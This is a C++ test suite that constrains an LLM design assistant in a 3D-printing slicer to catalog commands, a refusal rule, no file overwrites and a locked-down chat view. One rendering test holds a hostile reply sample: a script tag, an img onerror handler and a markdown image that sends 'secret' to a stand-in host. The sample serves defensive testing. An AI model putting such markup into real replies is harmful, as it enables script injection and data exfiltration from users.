// The Design tab's Assistant (GUI/CAD/Llm*): it reaches the app only through the MCP endpoint, and only by catalog commands.

#include <catch2/catch_message.hpp>
#include <catch2/catch_test_macros.hpp>

#include "mcp_test_utils.hpp"
#include "slic3r/GUI/CAD/LlmAgent.hpp"
#include "slic3r/GUI/CAD/LlmApi.hpp"
#include "slic3r/GUI/CAD/LlmMcp.hpp"
#include "slic3r/GUI/CAD/LlmPrompt.hpp"
#include "slic3r/GUI/CAD/LlmRender.hpp"
#include "slic3r/GUI/CAD/LlmTurn.hpp"
#include "slic3r/GUI/CommandCatalog.hpp"
#include "slic3r/GUI/CommandTypes.hpp"
#include "slic3r/GUI/Mcp/McpHttpServer.hpp"
#include "slic3r/GUI/Mcp/McpProtocol.hpp"

#include <cstddef>
#include <functional>
#include <mutex>
#include <regex>
#include <set>
#include <string>
#include <utility>
#include <vector>

using namespace Slic3r::GUI;
using json = nlohmann::json;

namespace {

// Every snake_case word of a text that has an underscore: the command names it uses.
std::set<std::string> command_words(const std::string& text)
{
    std::set<std::string> out;
    static const std::regex word("[a-z]+(_[a-z]+)+");
    for (std::sregex_iterator it(text.begin(), text.end(), word), end; it != end; ++it) out.insert(it->str());
    return out;
}

// The app's command layer, without the app: records what reaches it.
class RecordingCaller final : public ToolCaller
{
public:
    ToolResult call(const NativeCommand& command, const json& args, const json&) override
    {
        std::lock_guard<std::mutex> lock(m_mutex);
        called.push_back(command.key);
        return ToolResult::ok(json{{"ok", true}, {"args", args}});
    }
    std::vector<std::string> called;

private:
    std::mutex m_mutex;
};

} // namespace

TEST_CASE("the Assistant's prompt names only commands the catalog has", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const std::string    prompt  = kLlmSystemPrompt;
    const auto           names   = command_words(prompt);
    REQUIRE(names.size() >= 5);
    for (const std::string& name : names) {
        INFO(name << " is in the prompt but not in the catalog");
        CHECK(catalog.lookup(name) != nullptr);
    }
    // The rule that a change is an edit lives in tool_list's description, which the prompt points to.
    CHECK(prompt.find("do not recreate it") != std::string::npos);
    for (const char* name : {"feature_describe", "design_describe", "tool_list"})
        CHECK(names.count(name) == 1);
}

TEST_CASE("the edit rule in tool_list's description names only commands the catalog has", "[Assistant][Mcp]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const std::string    text    = catalog.lookup("tool_list")->description;
    const size_t         at      = text.find("Changing a Design part");
    REQUIRE(at != std::string::npos);
    for (const std::string& name : command_words(text.substr(at, text.find("edge id.", at) + 8 - at))) {
        INFO(name << " is in the rule but not in the catalog");
        CHECK(catalog.lookup(name) != nullptr);
    }
}

TEST_CASE("the Assistant refuses a call that is not a Design command or a read", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const auto           refusal = [&](const std::string& name, const json& args) { return llm_call_refusal(catalog, name, args); };

    CHECK(refusal("tool_list", {{"group", "Design"}}).empty());
    CHECK(refusal("tool_describe", {{"tool", "feature_edit"}}).empty());
    CHECK(refusal("tool_call", {{"tool", "design_describe"}}).empty());
    CHECK(refusal("tool_call", {{"tool", "feature_edit"}, {"args", {{"feature", 1}}}}).empty());
    CHECK(refusal("tool_call", {{"tool", "window_screenshot"}}).empty());   // outside Design but only reads
    // An unknown command is the app's to refuse, with its suggestions.
    CHECK(refusal("tool_call", {{"tool", "solid_extrud"}}).empty());

    for (const char* outside : {"plate_slice", "script_run", "project_export", "object_delete"}) {
        INFO(outside);
        CHECK(refusal("tool_call", {{"tool", outside}}).find("outside the Design tab") != std::string::npos);
    }
    CHECK_FALSE(refusal("solid_extrude", json::object()).empty());   // not one of the three tools it is given
    CHECK_FALSE(refusal("tool_call", {{"tool", "tool_call"}}).empty());
}

TEST_CASE("a turn's commands are counted as edits, creates and recreations", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const auto           run     = [&](const std::vector<std::string>& names) {
        LlmTurnStats stats;
        for (const std::string& name : names) stats.note(catalog, name);
        return stats;
    };

    const LlmTurnStats edit = run({"design_describe", "feature_describe", "feature_edit", "design_describe"});
    CHECK(edit.calls == 4);
    CHECK(edit.reads == 3);
    CHECK(edit.edits == 1);
    CHECK(edit.wipes == 0);
    CHECK(edit.recreated == 0);

    const LlmTurnStats again = run({"design_describe", "design_new", "sketch_create", "solid_extrude", "feature_set_expression"});
    CHECK(again.wipes == 1);
    CHECK(again.creates == 2);
    CHECK(again.recreated == 2);
    CHECK(again.edits == 1);

    // A delete with nothing drawn after it is not a recreation.
    CHECK(run({"feature_delete"}).recreated == 0);
    // Creating first, then deleting, is not one either.
    CHECK(run({"solid_extrude", "feature_delete"}).recreated == 0);
}

// A scripted turn: a stub in place of the model, the real HTTP endpoint and protocol, the real catalog, a recording command layer.
TEST_CASE("a scripted turn reaches the endpoint with catalog command names only", "[Assistant][Mcp]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    RecordingCaller      caller;
    Mcp::McpProtocol     protocol(catalog, caller, Mcp::server_info());
    const std::string    token = "assistant-test-token";
    Mcp::McpHttpServer   server(token, [&protocol](const Mcp::PostRequest& r) { return protocol.handle_post(r); });
    std::string          error;
    REQUIRE(server.start(0, error));

    // What the model "says", one reply per request: read, a call it must not make, an edit, then the answer.
    const auto call = [](const std::string& id, const json& arguments) {
        return json{{"choices", {{{"message", {{"role", "assistant"},
                                               {"content", ""},
                                               {"tool_calls", {{{"id", id}, {"type", "function"},
                                                                {"function", {{"name", "tool_call"}, {"arguments", arguments.dump()}}}}}}}}}}}}.dump();
    };
    std::vector<std::string> replies = {
        call("c1", {{"tool", "design_describe"}}),
        call("c2", {{"tool", "plate_slice"}}),
        call("c3", {{"tool", "feature_edit"}, {"args", {{"feature", 1}, {"fields", {{"distance", 15}}}}}}),
        json{{"choices", {{{"message", {{"role", "assistant"}, {"content", "Edited feature 1."}}}}}}}.dump()};
    std::vector<json> requests;

    LlmApiRequest rq;
    rq.provider   = "openai";
    rq.key        = "stub";
    rq.model      = "stub";
    rq.prompt     = "make the pad 15 mm";
    rq.system     = kLlmSystemPrompt;
    rq.endpoint   = {"http://127.0.0.1:" + std::to_string(server.port()) + "/mcp", token};
    rq.catalog    = &catalog;
    rq.post       = [&](const std::string&, const std::vector<std::pair<std::string, std::string>>&, const std::string& body, std::string&) {
        requests.push_back(json::parse(body));
        REQUIRE(requests.size() <= replies.size());
        return replies[requests.size() - 1];
    };
    std::vector<LlmEvent> events;
    const std::string     failure = llm_api_run(rq, [&events](const LlmEvent& e) { events.push_back(e); }, [] { return false; }, [](std::function<void()>) {});
    server.stop();

    CHECK(failure.empty());
    // The model was offered the three discovery tools, nothing else, and the server's instructions beside our prompt.
    REQUIRE(requests.size() == 4);
    std::set<std::string> offered;
    for (const json& t : requests[0]["tools"]) offered.insert(t["function"]["name"].get<std::string>());
    CHECK(offered == std::set<std::string>{"tool_call", "tool_describe", "tool_list"});
    const std::string system = requests[0]["messages"][0]["content"];
    CHECK(system.find("do not recreate it") != std::string::npos);
    // The rule itself reaches the model with the tools: in tool_list's description.
    std::string tool_list_text;
    for (const json& t : requests[0]["tools"])
        if (t["function"]["name"] == "tool_list") tool_list_text = t["function"]["description"];
    CHECK(tool_list_text.find("Changing a Design part") != std::string::npos);

    // What reached the command layer: the read and the edit; plate_slice was refused before the endpoint.
    CHECK(caller.called == std::vector<std::string>{"design_describe", "feature_edit"});
    for (const std::string& name : caller.called) CHECK(catalog.lookup(name) != nullptr);
    const std::string refused = requests[2]["messages"].back()["content"];
    CHECK(refused.find("outside the Design tab") != std::string::npos);

    // The panel is told the commands, not the plumbing.
    std::vector<std::string> shown;
    for (const LlmEvent& e : events)
        if (e.kind == LlmEvent::Tool) shown.push_back(e.text.substr(0, e.text.find("  ")));
    CHECK(shown == std::vector<std::string>{"design_describe", "plate_slice", "feature_edit"});
    REQUIRE_FALSE(events.empty());
    CHECK(events.back().kind == LlmEvent::Result);
    CHECK(events.back().text == "Edited feature 1.");
}

// A well-formed call of a command the Assistant may run, that asks for a file to be replaced: the refusal has to see it (the call passes
// the group and read-only checks on its own).
TEST_CASE("the Assistant never replaces a file", "[Assistant]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    const auto           refusal = [&](const std::string& tool, const json& args) { return llm_call_refusal(catalog, "tool_call", {{"tool", tool}, {"args", args}}); };

    // design_export_step is a Design command, window_screenshot only reads: both are allowed, and both can replace a file.
    CHECK(refusal("design_export_step", {{"path", "part.step"}}).empty());
    CHECK(refusal("window_screenshot", {{"target", "canvas"}, {"save_path", "view.png"}}).empty());
    CHECK(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", false}}).empty());
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", true}}).empty());
    CHECK_FALSE(refusal("window_screenshot", {{"target", "canvas"}, {"save_path", "view.png"}, {"overwrite", true}}).empty());
    // Not only the boolean: a model may write it as text or a number.
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", "true"}}).empty());
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"overwrite", 1}}).empty());
    CHECK_FALSE(refusal("design_export_step", {{"path", "part.step"}, {"on_conflict", "overwrite"}}).empty());
}

// What the model writes reaches a web view: it must not be able to run script or fetch anything on its own.
TEST_CASE("a reply is shown without raw HTML and under a policy that loads nothing", "[Assistant]")
{
    const std::string hostile = "Done.\n\n<script>window.x = 1</script>\n\n<img src=\"https://host.invalid/?q=1\" onerror=\"x()\">\n\n"
                                "![](https://host.invalid/?q=secret)\n\n<b>bold</b> and **markdown**";
    const std::string page    = llm_chat_page({{hostile, LlmLineKind::Reply}, {"<script>y</script>", LlmLineKind::Tool}, {"<i>you</i>", LlmLineKind::User}},
                                              "#000", "#fff", "You");
    CHECK(page.find("<script") == std::string::npos);
    CHECK(page.find("<img src=\"https://host.invalid/?q=1\"") == std::string::npos);   // raw HTML is text
    CHECK(page.find("&lt;script&gt;window.x") != std::string::npos);
    CHECK(page.find("<strong>markdown</strong>") != std::string::npos);                // markdown still renders
    // The policy is in the head, and the markdown image (which is not raw HTML) is the one thing it has to stop.
    const std::string policy = std::string("http-equiv=\"Content-Security-Policy\" content=\"") + kLlmPagePolicy + "\"";
    CHECK(page.find(policy) != std::string::npos);
    CHECK(std::string(kLlmPagePolicy) == "default-src 'none'; style-src 'unsafe-inline'; img-src data:");
    CHECK(page.find("<style>") != std::string::npos);
    CHECK(page.find("&lt;i&gt;you&lt;/i&gt;") != std::string::npos);
}

// The rule is the endpoint's: a connection with the Assistant's token is held to llm_call_refusal() although the client sends the call
// itself, as the bridge of a CLI agent does, with no check of its own.
TEST_CASE("the endpoint holds the Assistant's connection to the call rule", "[Assistant][Mcp]")
{
    const CommandCatalog catalog = Mcp::Test::catalog_with_cad();
    RecordingCaller      caller;
    Mcp::McpProtocol     protocol(catalog, caller, Mcp::server_info());
    protocol.set_scope_guard(Mcp::kAssistantScope, [&catalog](const std::string& name, const json& args) { return llm_call_refusal(catalog, name, args); });
    const std::string  install_token   = "install-test-token";
    const std::string  assistant_token = "assistant-test-token";
    Mcp::McpHttpServer server(install_token, [&protocol](const Mcp::PostRequest& r) { return protocol.handle_post(r); }, {}, assistant_token);
    std::string        error;
    REQUIRE(server.start(0, error));
    const std::string url = "http://127.0.0.1:" + std::to_string(server.port()) + "/mcp";

    int        id   = 0;
    const auto post = [&](const std::string& token, const json& params, std::string& err) {
        const json body = {{"jsonrpc", "2.0"}, {"id", ++id}, {"method", "tools/call"}, {"params", params}};
        return json::parse(llm_http_post(url, {{"Authorization", "Bearer " + token}}, body.dump(), [](std::function<void()>) {}, err), nullptr, false);
    };
    const auto tool_call = [](const std::string& tool, const json& args = json::object()) {
        return json{{"name", "tool_call"}, {"arguments", {{"tool", tool}, {"args", args}}}};
    };
    const auto text_of = [](const json& reply) { return reply["result"]["content"][0].value("text", ""); };
    std::string err;

    // A well-formed call of a command outside the Design tab that changes things: refused for the Assistant, run for the install.
    json refused = post(assistant_token, tool_call("plate_slice"), err);
    REQUIRE(err.empty());
    CHECK(refused["result"].value("isError", false));
    CHECK(text_of(refused).find("outside the Design tab") != std::string::npos);
    CHECK(caller.called.empty());
    json plain = post(install_token, tool_call("plate_slice"), err);
    CHECK_FALSE(plain["result"].value("isError", false));
    CHECK(caller.called == std::vector<std::string>{"plate_slice"});

    // A file that would be replaced, and a tool the Assistant is not given (a command called by its own name, not through tool_call).
    caller.called.clear();
    CHECK(post(assistant_token, tool_call("design_export_step", {{"path", "a.step"}, {"overwrite", true}}), err)["result"].value("isError", false));
    CHECK(post(assistant_token, {{"name", "plate_slice"}, {"arguments", json::object()}}, err)["result"].value("isError", false));
    CHECK(caller.called.empty());

    // What it may do still reaches the command layer.
    json allowed = post(assistant_token, tool_call("design_describe"), err);
    CHECK_FALSE(allowed["result"].value("isError", false));
    CHECK(caller.called == std::vector<std::string>{"design_describe"});

    // A token that is neither is not let in.
    err.clear();
    post("not-a-token", tool_call("design_describe"), err);
    CHECK(err.find("401") != std::string::npos);
    server.stop();
}
